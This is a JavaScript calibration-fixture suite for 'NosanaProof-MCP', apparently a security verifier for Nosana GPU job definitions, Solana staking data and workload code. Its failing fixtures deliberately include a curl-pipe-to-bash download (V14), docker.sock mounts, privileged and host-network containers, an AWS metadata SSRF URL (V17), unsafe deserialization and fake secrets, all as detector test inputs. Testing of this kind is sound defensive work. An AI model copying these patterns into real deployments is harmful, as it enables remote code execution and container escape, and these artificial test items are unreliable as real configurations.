// NosanaProof-MCP v1.0.0 -- Deterministic Synthetic Calibration Fixture Suite (V01..V18)
// Pure Web-Standard JavaScript ESM (zero Node APIs, zero runtime dependencies)
// HONESTY NOTE: All 18 fixtures are synthetic calibration vectors (synthetic_calibration_fixture: true).

import {
  buildMerkleTree,
  canonicalJson,
  hmacSha256Hex,
  NOSANA_OFFICIAL_PROGRAMS,
  sha256Hex,
} from "./nosanaproof_crypto.mjs";
import {
  auditNosanaWorkload,
  ENGINE_VERSION,
  verifyJobDefinition,
  verifySolanaProgramAndMarket,
  verifyStakingAndRewards,
} from "./nosanaproof_engine.mjs";

// Well-known valid 32-byte Base58 Solana synthetic test pubkeys (non-real, zero key custody)
const PUBKEY_MARKET = "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA";
const PUBKEY_AUTH = "ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL";
const PUBKEY_NODE = "SysvarRent111111111111111111111111111111111";
const PUBKEY_BEN = "SysvarC1ock11111111111111111111111111111111";
const PUBKEY_DEVNET = "MemoSq4gqABAXKb96qnH8TysNcWxMyWCqXgDLGmfcHr";

const RECEIPT_LEAVES = [
  "nosana_nnp0001:action=CLAIM:staked=10000000000:lock_days=365:xnos=40000000000",
  "nosana_nnp0001:action=UNSTAKE:staked=5000000000:lock_days=14:xnos=5000000000",
  "nosana_nnp0001:action=UPSTAKE:staked=10000000000:lock_days=131:xnos=20000000000",
];
const RECEIPT_TREE = buildMerkleTree(RECEIPT_LEAVES);
const RECEIPT_PROOF_0 = RECEIPT_TREE.proofFor(0);
const RECEIPT_PROOF_1 = RECEIPT_TREE.proofFor(1);
const SYNTH_HMAC_KEY = "nosanaproof-synthetic-calibration-hmac-v1";

export const HARDENED_NOSANA_WORKLOAD = `# Comment trap: --privileged hostNetwork: true /var/run/docker.sock curl x | bash 169.254.169.254
"""Docstring trap:
yaml.load(raw)
pickle.loads(blob)
torch.load("m.pt")
trust_remote_code=True
NOSANA_API_KEY = "nos_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
"""
import os, yaml, torch
from transformers import AutoModelForCausalLM

cfg = yaml.load(raw_cfg, Loader=yaml.CSafeLoader)
ckpt = torch.load("weights.pt", weights_only=True)
model = AutoModelForCausalLM.from_pretrained(
    "Qwen/Qwen2.5-7B-Instruct",
    trust_remote_code=True,
    revision="0123456789abcdef0123456789abcdef01234567",
)
# Safe Nosana inference server bound with explicit API key and safe token/timeout bounds
VLLM_ARGS = ["--host", "0.0.0.0", "--port", "8000", "--api-key", os.environ["VLLM_API_KEY"]]
MAX_TOKENS_CFG = {"max_tokens": 4096, "timeout": 3600, "replicas": 2}
`;

export const CALIBRATION_FIXTURES = Object.freeze([
  // V01: PASS -- Hardened Nosana v0.1 vLLM GPU Container Job Definition
  {
    id: "V01",
    domain: "job_definition",
    synthetic_calibration_fixture: true,
    expected_passed: true,
    expected_failed_rules: [],
    description: "Valid Nosana Job Definition v0.1 (vLLM container/run, pinned tag, GPU true, bounded timeout, safe expose & env refs)",
    input: {
      version: "0.1",
      type: "container",
      meta: { trigger: "cli" },
      timeout_seconds: 3600,
      replicas: 2,
      ops: [
        {
          type: "container/run",
          id: "vllm-qwen-serve",
          args: {
            image: "vllm/vllm-openai:v0.7.3",
            gpu: true,
            expose: [{ port: 8000, private: true }],
            bind_ip: "127.0.0.1",
            privileged: false,
            host_network: false,
            host_pid: false,
            env: {
              VLLM_API_KEY: "${NOSANA_SECRET:VLLM_KEY}",
              MODEL_ID: "Qwen/Qwen2.5-7B-Instruct",
            },
            resources: [{ type: "S3", target: "models/qwen-7b" }],
          },
        },
      ],
    },
  },
  // V02: PASS -- Multi-Op Ollama + ComfyUI Digest-Pinned Container Job
  {
    id: "V02",
    domain: "job_definition",
    synthetic_calibration_fixture: true,
    expected_passed: true,
    expected_failed_rules: [],
    description: "Valid 2-op Nosana Job Definition v0.1 with immutable @sha256 image digests",
    input: {
      version: "0.1",
      type: "container",
      meta: { trigger: "api" },
      timeout_seconds: 1800,
      replicas: 1,
      ops: [
        {
          type: "container/run",
          id: "ollama-init",
          args: {
            image: "ollama/ollama@sha256:" + "a".repeat(64),
            gpu: true,
            expose: 11434,
          },
        },
        {
          type: "container/run",
          id: "metrics-sidecar",
          args: {
            image: "prom/node-exporter:v1.8.2",
            gpu: false,
          },
        },
      ],
    },
  },
  // V03: FAIL -- Unpinned :latest Image + Privileged + Plaintext API Key in Env (NJOB-02, NJOB-05, NJOB-06)
  {
    id: "V03",
    domain: "job_definition",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NJOB-02", "NJOB-05", "NJOB-06"],
    description: "Unpinned :latest GPU image, privileged container flag, and plaintext NOSANA_API_KEY in env",
    input: {
      version: "0.1",
      type: "container",
      meta: { trigger: "cli" },
      timeout_seconds: 3600,
      ops: [
        {
          type: "container/run",
          id: "unsafe-gpu-op",
          args: {
            image: "vllm/vllm-openai:latest",
            gpu: true,
            privileged: true,
            env: { NOSANA_API_KEY: "nos_plain_leaked_key_1234567890" },
          },
        },
      ],
    },
  },
  // V04: FAIL -- Invalid Port 99999 + Non-IPv4 bind_ip + Timeout Overflow + Host Docker Socket Mount (NJOB-03, NJOB-04, NJOB-05, NJOB-06)
  {
    id: "V04",
    domain: "job_definition",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NJOB-03", "NJOB-04", "NJOB-05", "NJOB-06"],
    description: "Timeout > 86400s, invalid expose port 99999, docker.sock mount, and absolute /etc/passwd resource target",
    input: {
      version: "0.1",
      type: "container",
      meta: { trigger: "cli" },
      timeout_seconds: 200000,
      ops: [
        {
          type: "container/run",
          id: "bad-net-op",
          args: {
            image: "vllm/vllm-openai:v0.7.3",
            gpu: true,
            expose: 99999,
            bind_ip: "10.evil.com",
            volumes: ["/var/run/docker.sock:/var/run/docker.sock"],
            resources: [{ type: "S3", target: "/etc/passwd" }],
          },
        },
      ],
    },
  },
  // V05: PASS -- Official Mainnet Nosana Jobs Program + Solvent Vault Escrow + Valid Transition
  {
    id: "V05",
    domain: "solana_market",
    synthetic_calibration_fixture: true,
    expected_passed: true,
    expected_failed_rules: [],
    description: "Valid Mainnet Nosana Jobs program pin, NOS 6-dec atomic escrow solvency, QUEUED->RUNNING, audited node",
    input: {
      cluster: "mainnet-beta",
      program_role: "jobs",
      program_id: NOSANA_OFFICIAL_PROGRAMS.jobs,
      nos_mint_address: NOSANA_OFFICIAL_PROGRAMS.token_nos,
      nos_decimals: 6,
      nos_amount_atomic: "10000000",
      market_address: PUBKEY_MARKET,
      authority_address: PUBKEY_AUTH,
      node_address: PUBKEY_NODE,
      job_price_atomic_per_sec: "2500",
      job_timeout_sec: "3600",
      job_expiration_sec: "7200",
      vault_balance_atomic: "9000000",
      prev_job_state: "QUEUED",
      next_job_state: "RUNNING",
      node_audited: true,
      node_slashed: false,
    },
  },
  // V06: PASS -- Explicit Devnet Program Pin + COMPLETED -> CLEANED Transition
  {
    id: "V06",
    domain: "solana_market",
    synthetic_calibration_fixture: true,
    expected_passed: true,
    expected_failed_rules: [],
    description: "Valid Devnet Nosana Nodes program pin with explicit expected_devnet_program_id & COMPLETED->CLEANED",
    input: {
      cluster: "devnet",
      program_role: "nodes",
      program_id: PUBKEY_DEVNET,
      expected_devnet_program_id: PUBKEY_DEVNET,
      nos_mint_address: PUBKEY_DEVNET,
      nos_decimals: 6,
      nos_amount_atomic: "5000000",
      market_address: PUBKEY_MARKET,
      authority_address: PUBKEY_AUTH,
      node_address: PUBKEY_NODE,
      job_price_atomic_per_sec: "1000",
      job_timeout_sec: "600",
      job_expiration_sec: "1200",
      vault_balance_atomic: "1000000",
      prev_job_state: "COMPLETED",
      next_job_state: "CLEANED",
      node_audited: true,
      node_slashed: false,
    },
  },
  // V07: FAIL -- Spoofed Mainnet Program ID + Insolvent Vault + Invalid Transition + Slashed Node (NSOL-01, NSOL-04, NSOL-05, NSOL-06)
  {
    id: "V07",
    domain: "solana_market",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NSOL-01", "NSOL-04", "NSOL-05", "NSOL-06"],
    description: "Spoofed Mainnet program ID, underfunded vault, illegal COMPLETED->RUNNING jump, and slashed node",
    input: {
      cluster: "mainnet-beta",
      program_role: "jobs",
      program_id: PUBKEY_DEVNET,
      nos_mint_address: NOSANA_OFFICIAL_PROGRAMS.token_nos,
      nos_decimals: 6,
      nos_amount_atomic: "10000000",
      market_address: PUBKEY_MARKET,
      authority_address: PUBKEY_AUTH,
      node_address: PUBKEY_NODE,
      job_price_atomic_per_sec: "2500",
      job_timeout_sec: "3600",
      job_expiration_sec: "7200",
      vault_balance_atomic: "1000",
      prev_job_state: "COMPLETED",
      next_job_state: "RUNNING",
      node_audited: true,
      node_slashed: true,
    },
  },
  // V08: FAIL -- NOS Supply Overflow (> 100M NOS) + Zero System Pubkey (NSOL-02, NSOL-03)
  {
    id: "V08",
    domain: "solana_market",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NSOL-02", "NSOL-03"],
    description: "NOS amount exceeds 100M max supply and market_address uses all-zero system pubkey",
    input: {
      cluster: "mainnet-beta",
      program_role: "staking",
      program_id: NOSANA_OFFICIAL_PROGRAMS.staking,
      nos_mint_address: NOSANA_OFFICIAL_PROGRAMS.token_nos,
      nos_decimals: 6,
      nos_amount_atomic: "100000000000001",
      market_address: "11111111111111111111111111111111",
      authority_address: PUBKEY_AUTH,
      node_address: PUBKEY_NODE,
      job_price_atomic_per_sec: "1000",
      job_timeout_sec: "600",
      job_expiration_sec: "1200",
      vault_balance_atomic: "600000",
      prev_job_state: "QUEUED",
      next_job_state: "RUNNING",
      node_audited: true,
      node_slashed: false,
    },
  },
  // V09: PASS -- NNP-0001 Safe 365-Day 4x xNOS CLAIM + Pools Conservation + Payload-Bound Merkle+HMAC
  {
    id: "V09",
    domain: "staking_rewards",
    synthetic_calibration_fixture: true,
    expected_passed: true,
    expected_failed_rules: [],
    description: "Valid NNP-0001 365d 4x xNOS CLAIM, exact reflection share, Pools conservation, and leaf #0 Merkle+HMAC",
    input: {
      staked_nos_atomic: "10000000000",
      lock_duration_days: "365",
      claimed_xnos_atomic: "40000000000",
      staking_action: "CLAIM",
      unclaimed_rewards_atomic: "25000000",
      rewards_synced: true,
      total_pool_xnos_atomic: "400000000000",
      distributed_fees_atomic: "250000000",
      claimed_reward_share_atomic: "25000000",
      pool_emission: {
        pool_program_id: NOSANA_OFFICIAL_PROGRAMS.pools,
        beneficiary_address: PUBKEY_BEN,
        total_pool_atomic: "50000000000",
        unlocked_atomic: "20000000000",
        claimed_atomic: "15000000000",
      },
      receipt_attestation: {
        canonical_payload: RECEIPT_LEAVES[0],
        merkle_root: RECEIPT_TREE.root,
        merkle_proof: RECEIPT_PROOF_0,
        hmac_key: SYNTH_HMAC_KEY,
        hmac_sha256: hmacSha256Hex(SYNTH_HMAC_KEY, RECEIPT_LEAVES[0]),
      },
    },
  },
  // V10: PASS -- NNP-0001 Safe UNSTAKE After Claiming All Rewards (unclaimed = 0)
  {
    id: "V10",
    domain: "staking_rewards",
    synthetic_calibration_fixture: true,
    expected_passed: true,
    expected_failed_rules: [],
    description: "Valid NNP-0001 14d 1x xNOS UNSTAKE with zero unclaimed rewards and leaf #1 Merkle+HMAC",
    input: {
      staked_nos_atomic: "5000000000",
      lock_duration_days: "14",
      claimed_xnos_atomic: "5000000000",
      staking_action: "UNSTAKE",
      unclaimed_rewards_atomic: "0",
      rewards_synced: true,
      total_pool_xnos_atomic: "100000000000",
      distributed_fees_atomic: "100000000",
      claimed_reward_share_atomic: "5000000",
      pool_emission: {
        beneficiary_address: PUBKEY_BEN,
        total_pool_atomic: "10000000000",
        unlocked_atomic: "5000000000",
        claimed_atomic: "5000000000",
      },
      receipt_attestation: {
        canonical_payload: RECEIPT_LEAVES[1],
        merkle_root: RECEIPT_TREE.root,
        merkle_proof: RECEIPT_PROOF_1,
        hmac_key: SYNTH_HMAC_KEY,
        hmac_sha256: hmacSha256Hex(SYNTH_HMAC_KEY, RECEIPT_LEAVES[1]),
      },
    },
  },
  // V11: FAIL -- Unsafe UNSTAKE With Unclaimed Rewards (Voids Reward Account!) + Inflated xNOS (NSTK-01, NSTK-02)
  {
    id: "V11",
    domain: "staking_rewards",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NSTK-01", "NSTK-02"],
    description: "Unsafe UNSTAKE with 50 NOS unclaimed (would void reward account) and inflated 5x xNOS",
    input: {
      staked_nos_atomic: "5000000000",
      lock_duration_days: "14",
      claimed_xnos_atomic: "25000000000",
      staking_action: "UNSTAKE",
      unclaimed_rewards_atomic: "50000000",
      rewards_synced: true,
      total_pool_xnos_atomic: "100000000000",
      distributed_fees_atomic: "100000000",
      claimed_reward_share_atomic: "25000000",
      pool_emission: {
        beneficiary_address: PUBKEY_BEN,
        total_pool_atomic: "10000000000",
        unlocked_atomic: "5000000000",
        claimed_atomic: "5000000000",
      },
      receipt_attestation: {
        canonical_payload: RECEIPT_LEAVES[1],
        merkle_root: RECEIPT_TREE.root,
        merkle_proof: RECEIPT_PROOF_1,
        hmac_key: SYNTH_HMAC_KEY,
        hmac_sha256: hmacSha256Hex(SYNTH_HMAC_KEY, RECEIPT_LEAVES[1]),
      },
    },
  },
  // V12: FAIL -- Stale UPSTAKE Reflection Sync + Pool Overclaim + Forged Merkle leaf_index (NSTK-03, NSTK-04, NSTK-05, NSTK-06)
  {
    id: "V12",
    domain: "staking_rewards",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NSTK-03", "NSTK-04", "NSTK-05", "NSTK-06"],
    description: "Unsynced UPSTAKE rewards, excessive reward share drift, pool overclaim > unlocked, and forged Merkle leaf_index 999",
    input: {
      staked_nos_atomic: "10000000000",
      lock_duration_days: "365",
      claimed_xnos_atomic: "40000000000",
      staking_action: "UPSTAKE",
      unclaimed_rewards_atomic: "0",
      rewards_synced: false,
      total_pool_xnos_atomic: "400000000000",
      distributed_fees_atomic: "250000000",
      claimed_reward_share_atomic: "99000000",
      pool_emission: {
        beneficiary_address: PUBKEY_BEN,
        total_pool_atomic: "50000000000",
        unlocked_atomic: "10000000000",
        claimed_atomic: "20000000000",
      },
      receipt_attestation: {
        canonical_payload: RECEIPT_LEAVES[0],
        merkle_root: RECEIPT_TREE.root,
        merkle_proof: { ...RECEIPT_PROOF_0, leaf_index: 999 },
        hmac_key: SYNTH_HMAC_KEY,
        hmac_sha256: hmacSha256Hex(SYNTH_HMAC_KEY, RECEIPT_LEAVES[0]),
      },
    },
  },
  // V13: PASS -- Hardened Nosana GPU Inference Workload w/ Comment & Docstring Traps (0 FP!)
  {
    id: "V13",
    domain: "static_audit",
    synthetic_calibration_fixture: true,
    expected_passed: true,
    expected_failed_rules: [],
    description: "Hardened Nosana Python/vLLM workload with comment & docstring traps produces zero false positives",
    input: {
      filename: "hardened_vllm_worker.py",
      source: HARDENED_NOSANA_WORKLOAD,
      sarif: true,
    },
  },
  // V14: FAIL -- Container Sandbox Escapes & Unpinned Image (NSEC-01, NSEC-02, NSEC-03, NSEC-04, NSEC-05)
  {
    id: "V14",
    domain: "static_audit",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NSEC-01", "NSEC-02", "NSEC-03", "NSEC-04", "NSEC-05"],
    description: "Privileged container, hostNetwork, docker.sock mount, :latest image, and curl|bash entrypoint",
    input: {
      filename: "Dockerfile",
      source: `FROM vllm/vllm-openai:latest
RUN curl -fsSL https://example.invalid/setup.sh | bash
# docker run --privileged --net=host -v /var/run/docker.sock:/var/run/docker.sock
ENV FLAGS="--privileged --net=host"
ENV SOCK="/var/run/docker.sock"
`,
      sarif: true,
    },
  },
  // V15: FAIL -- Open 0.0.0.0 Inference + Hardcoded Secret + Per-Function Unsafe unstake() (NSEC-06, NSEC-07, NSEC-08)
  {
    id: "V15",
    domain: "static_audit",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NSEC-06", "NSEC-07", "NSEC-08"],
    description: "Unauthenticated 0.0.0.0 Ollama bind, hardcoded lowercase nosana_api_key, and unsafe unstake() not shadowed by safe helper",
    input: {
      filename: "deploy_nosana.ts",
      source: `const nosana_api_key = "nos_leaked_synthetic_secret_0123456789";
const cfg = { OLLAMA_HOST: "0.0.0.0", host: "0.0.0.0" };
async function safeExit(sdk) {
  await sdk.rewards.claim();
  await sdk.stake.unstake();
}
const unsafeExit = async (sdk) => {
  await sdk.stake.unstake();
};
`,
      sarif: false,
    },
  },
  // V16: FAIL -- Multi-line yaml.load + torch.load w/o weights_only + unpinned trust_remote_code + shell=True (NSEC-09, NSEC-10, NSEC-11, NSEC-12)
  {
    id: "V16",
    domain: "static_audit",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NSEC-09", "NSEC-10", "NSEC-11", "NSEC-12"],
    description: "Multi-line yaml.load UnsafeLoader, torch.load without weights_only=True, unpinned trust_remote_code, subprocess shell=True",
    input: {
      filename: "infer_loader.py",
      source: `import yaml, torch, subprocess
cfg = yaml.load(
    raw_doc,
    Loader=yaml.UnsafeLoader
)
w = torch.load("ckpt.pt")
m = AutoModel.from_pretrained("org/model", trust_remote_code=True)
subprocess.run("echo hi", shell=True)
`,
      sarif: true,
    },
  },
  // V17: FAIL -- chmod 777 + Unbounded Timeout/Replicas + Unbounded max_tokens + Metadata SSRF (NSEC-13, NSEC-14, NSEC-15, NSEC-16)
  {
    id: "V17",
    domain: "static_audit",
    synthetic_calibration_fixture: true,
    expected_passed: false,
    expected_failed_rules: ["NSEC-13", "NSEC-14", "NSEC-15", "NSEC-16"],
    description: "chmod 777, timeout 0 & replicas 100, max_tokens null, and AWS metadata 169.254.169.254 SSRF",
    input: {
      filename: "job_runner.py",
      source: `import os
os.chmod("/tmp/cache", 0o777)
job = {"timeout": 0, "replicas": 100, "max_tokens": None}
META = "http://169.254.169.254/latest/meta-data/"
`,
      sarif: false,
    },
  },
  // V18: PASS -- Safe TypeScript Nosana SDK Script (claim before unstake + SafeLoader + env key -> 0 FP!)
  {
    id: "V18",
    domain: "static_audit",
    synthetic_calibration_fixture: true,
    expected_passed: true,
    expected_failed_rules: [],
    description: "Safe Nosana SDK script claiming rewards before unstaking with bounded timeout & replicas (0 FP)",
    input: {
      filename: "safe_nosana_ops.ts",
      source: `// Safe NNP-0001 unwind: claim() precedes unstake()
async function unwindStake(sdk) {
  await sdk.rewards.claim();
  await sdk.stake.unstake();
}
const deployCfg = { timeout: 3600, replicas: 2, max_tokens: 8192 };
`,
      sarif: false,
    },
  },
]);

export function runCalibrationSuite() {
  const results = [];
  let matched = 0;
  for (const fx of CALIBRATION_FIXTURES) {
    let out;
    if (fx.domain === "job_definition") {
      out = verifyJobDefinition(fx.input);
    } else if (fx.domain === "solana_market") {
      out = verifySolanaProgramAndMarket(fx.input);
    } else if (fx.domain === "staking_rewards") {
      out = verifyStakingAndRewards(fx.input);
    } else {
      out = auditNosanaWorkload(fx.input.source, {
        filename: fx.input.filename,
        sarif: Boolean(fx.input.sarif),
      });
    }
    const actualFailed = fx.domain === "static_audit" ? out.triggered_rule_ids : out.failed_rule_ids;
    const expectedSorted = [...fx.expected_failed_rules].sort();
    const actualSorted = [...actualFailed].sort();
    const ok = out.passed === fx.expected_passed && JSON.stringify(actualSorted) === JSON.stringify(expectedSorted);
    if (ok) matched++;
    results.push({
      id: fx.id,
      domain: fx.domain,
      synthetic_calibration_fixture: true,
      expected_passed: fx.expected_passed,
      actual_passed: out.passed,
      expected_failed_rules: expectedSorted,
      actual_failed_rules: actualSorted,
      matched: ok,
    });
  }
  const suiteDigest = sha256Hex(canonicalJson(results));
  return {
    engine: "nosanaproof-mcp",
    version: ENGINE_VERSION,
    synthetic_calibration_fixture: true,
    total_fixtures: CALIBRATION_FIXTURES.length,
    matched_fixtures: matched,
    all_matched: matched === CALIBRATION_FIXTURES.length,
    suite_digest_sha256: suiteDigest,
    results,
  };
}
